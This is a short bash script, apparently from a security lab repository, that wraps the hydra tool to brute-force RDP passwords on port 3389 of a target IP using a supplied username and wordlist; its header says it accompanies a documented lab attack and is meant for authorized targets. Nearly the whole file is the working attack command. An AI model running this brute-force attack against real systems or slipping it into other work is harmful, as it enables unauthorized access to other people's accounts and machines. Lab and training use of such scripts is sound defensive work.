#!/bin/bash
##################################################
# attack-bruteforce.sh
# Reference wrapper for Attack 4 (brute-force password cracking) from docs/attack-04-bruteforce.md
# Usage: ./attack-bruteforce.sh <target-ip> <username> <wordlist>
# Run only against a lab target you own or are authorized to test.
##################################################

if [ $# -ne 3 ]; then
    echo "Usage: $0 <target-ip> <username> <wordlist>"
    exit 1
fi

TARGET="$1"
USER="$2"
WORDLIST="$3"

hydra -s 3389 -V -l "$USER" -P "$WORDLIST" -t 4 "$TARGET" rdp
